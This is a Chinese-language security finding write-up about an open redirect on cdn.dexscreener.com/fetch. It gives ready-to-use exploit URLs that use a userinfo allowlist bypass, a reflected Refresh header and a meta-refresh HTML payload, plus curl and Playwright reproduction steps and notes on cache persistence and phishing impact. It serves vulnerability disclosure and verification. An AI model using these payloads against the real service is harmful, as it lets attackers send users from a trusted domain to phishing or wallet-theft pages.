# cdn.dexscreener.com/fetch 开放重定向：反射 Refresh 头 + 同域渲染 HTML 的 meta refresh

## 0. 一句话

`GET https://cdn.dexscreener.com/fetch?src=<上游URL>` 既**逐字透传上游响应头**，又对上游 `text/html` 响应**以 text/html 在同域渲染**。
所以只要攻击者有一个能返回 `Refresh: 0;url=https://外部域/` 响应头的 HTTPS 端点（或能返回任意 HTML），
就能让 `cdn.dexscreener.com` 这个**品牌域 URL** 在真实浏览器顶层导航后跳到**任意外部域** —— 品牌域开放重定向成立。

## 1. 与同端点条目的关系（先读）

同端点还有一条 `dexscreener-cdn-fetch-response-header-reflection-set-cookie`（id 34964，finding 94）：
讲的是头透传 → Set-Cookie 注入 / Cookie Bomb / ACAO·ACAC 跨源读通道，category=ssrf。
本条是**同一根因的另一个利用面**（open-redirect），并**修正**那条 §6 里的一句宽泛描述：

> 「`Location` / `Refresh` 可控 → 代理本身可当品牌域上的开放重定向使用（返回 `Location: https://attacker/`）」

实测只有 **`Refresh` 头**与 **HTML `<meta http-equiv=refresh>`** 两条路能跳，`Location` 不行：
- 类上游 3xx：Worker **自己跟随** 302，客户端拿不到 `Location`（该面判死）；
- 类上游 200 + `Location`：浏览器**不跟随** 200 响应上的 Location。

## 2. 前置条件

1. `/fetch` 白名单可用 **userinfo 绕过**：`src=https://dd.dexscreener.com@<真正要连的主机>/<path>`
   —— 校验方看到 `dexscreener.com`，实际连接方是 `@` 后面的主机。
2. 一个公网 HTTPS 端点，满足其一即可：
   - 能自定义响应头（`https://httpbun.com/response-headers?Refresh=0%3Burl%3Dhttps%3A%2F%2Fexample.com%2Frd`、`httpbin.org/response-headers`、`postman-echo.com/response-headers`）；
   - 只能返回任意 HTML（`httpbun.com/base64/<base64>` 即可），用于 meta refresh 形态。
3. 受害者以**浏览器顶层导航**访问该 `cdn.dexscreener.com` URL。
   注意：站内生产页只以 `<img src="https://cdn.dexscreener.com/fetch?src=...">` 引用 /fetch，
   **没有** `<a href>` 或服务端 302 指向 /fetch —— 所以受害者是被直接投递这条链接，判影响时别写成"站内任意链接可点"。

## 3. 向量 A：反射 `Refresh` 响应头（需要控头）

### 3.1 头反射主证（curl）

```
GET /fetch?src=https%3A%2F%2Fdd.dexscreener.com%40httpbun.com%2Fresponse-headers
        %3FRefresh%3D0%253Burl%253Dhttps%253A%252F%252Fexample.com%252Frd HTTP/2
Host: cdn.dexscreener.com
User-Agent: <浏览器 UA>
```

```
HTTP/2 200
cache-control: public, max-age=15552000
refresh: 0;url=https://example.com/rd
content-type: application/json; charset=utf-8
```

判据：响应里出现**自己写的那条 `refresh`**，且 `refresh` 的取值与上游完全一致（Encoding 注意见 §6）。
同法可反射 `location: https://attacker.example/loc`、`content-type: text/html`（会把 JSON 响应改写成 HTML）。

### 3.2 一键复现命令

```bash
URL='https://cdn.dexscreener.com/fetch?src=https%3A%2F%2Fdd.dexscreener.com%40httpbun.com%2Fresponse-headers%3FRefresh%3D0%253Burl%253Dhttps%253A%252F%252Fexample.com%252Frd'
curl -sS -D - -o /dev/null "$URL" \
  | grep -iE '^(HTTP|refresh|content-type|cache-control|cf-cache-status)'
```

### 3.3 浏览器落地（决定性一步，curl 不算数）

```python
# playwright，headful 更稳（xvfb-run 亦可）
from playwright.sync_api import sync_playwright
import sys
URL = sys.argv[1]
with sync_playwright() as p:
    b = p.chromium.launch(headless=False)
    ctx = b.new_context(ignore_https_errors=True)
    pg = ctx.new_page()
    pg.on("framenavigated", lambda f: print("framenavigated:", f.url))
    pg.goto(URL, wait_until="load")
    pg.wait_for_timeout(3000)
    print("finalUrl=", pg.url)
    print("origin  =", pg.evaluate("location.origin"))
    print("title   =", pg.title())
    b.close()
```

实测输出：

```
framenavigated: https://cdn.dexscreener.com/fetch?src=... -> https://example.com/rd
finalUrl= https://example.com/rd
origin  = https://example.com
title   = Example Domain
```

### 3.4 基线对照（必须做）

同一 URL 去掉 `Refresh`，改上游返回 `X-Base=1`：

```
finalUrl= https://cdn.dexscreener.com/fetch?src=...
origin  = https://cdn.dexscreener.com
```

不跳转 ⇒ 跳转确由反射的 `Refresh` 驱动，不是浏览器/代理噪声。

### 3.5 缓存不剥离

`cache-control: public, max-age=15552000`（180 天），重复请求到 `cf-cache-status: HIT`（age=8）后：

```
cf-cache-status: HIT
refresh: 0;url=https://example.com/rd
```

浏览器仍 `finalUrl=https://example.com/rd`。**结论：CF 边缘缓存不剥离 Refresh，缓存命中后跳转依旧生效。**
范围限定：缓存键含完整 `src`，只对该条 URL 生效，不是全域缓存投毒。

## 4. 向量 B：上游返回 HTML 的 `<meta http-equiv=refresh>`（不控头也能跳）

上游返回任意 `text/html`，`/fetch` 就以 `text/html` 在**品牌域 origin** 渲染它，meta refresh 照样跳。
用 httpbun 的 base64 端点即可（无需自建服务）：

```
GET /fetch?src=https%3A%2F%2Fdd.dexscreener.com%40httpbun.com%2Fbase64%2F
      PHN2Zy...（base64: <html><head><meta http-equiv="refresh" content="0;url=https://example.com/metard"></head><body>zzqmarker</body></html>）
```

（上面那串 base64 按需自己算：`base64 -w0 page.html`，再整体 urlencode 成一层外层参数。）

实测：

```
HTTP/2 200
content-type: text/html
```

浏览器：`framenavigated -> https://example.com/metard`。

这条与「`/fetch` 同域渲染攻击者 HTML」是同一渲染面：**只要上游能给 HTML，就同时拥有品牌域上的任意 HTML 注入与跳转**，无需控制响应头。
（如果渲染面还能执行脚本，那就不只是开放重定向，而是同域 XSS —— 本条只登记已验证的跳转部分。）

## 5. 阴性面（别当成功）

| 变体 | 实测结果 | 结论 |
|---|---|---|
| `src=...httpbin.org/redirect-to?url=https://example.com/&status_code=302` | `/fetch` 回 200 + example.com 的 HTML（`cf-cache-status: HIT`），**无 Location** | Worker 自行跟随 3xx，Location 不透出 → 该面判死 |
| 上游 200 + `Location: https://attacker/` | 浏览器 finalUrl 仍为 cdn.dexscreener.com | 浏览器不跟随 200 上的 Location |
| 上游 301/302 到内网/外部 | 由 Worker 取回最终内容 | 不能用 3xx 做重定向，只能 `Refresh`/meta |

## 6. 失败常见原因

1. **只 curl 就下结论**：`refresh` 出现在响应头 ≠ 浏览器会跳；但反过来，浏览器不跳时先查是不是用了 Location/3xx 而不是 Refresh。
2. **`src` 只做一层 urlencode**：内层 `Refresh=0;url=https://...` 必须先在"上游 URL 的 query"里 urlencode，再把整个 src 作为外层参数 urlencode。只编一层会得到被截断的 `url=` 值，`refresh` 头就残缺。
3. **上游用了 3xx 跳转**：Worker 自己跟随，`Location` 永远到不了客户端。
4. **走会改写头的本地/平台代理**：可能剥离 `Refresh`，造成假阴性；能直连就 `--noproxy '*'`，浏览器侧 `ignore_https_errors=True`。
5. **拿 `<img>`/`fetch` 触发**：只有顶层导航才是可判定的开放重定向场景（子资源不改变地址栏）。
6. **白名单绕过姿势不对**：先确认白名单是子串/后缀匹配（`@` 前放品牌域有效）；若按解析后 host 校验，userinfo 无效，要换别的原语。

## 7. 影响与判级

- 位置：`cdn.dexscreener.com`（品牌域、真实证书）。
- 效果：品牌域 URL → 任意外部域，受害者地址栏从可信域跳到攻击者域（钓鱼页/伪造登录页/OAuth 或钱包回跳链路的"可信起点"）。
- 前提：受害者需被投递该链接（站内没有指向 /fetch 的 `<a href>`），因此定 medium。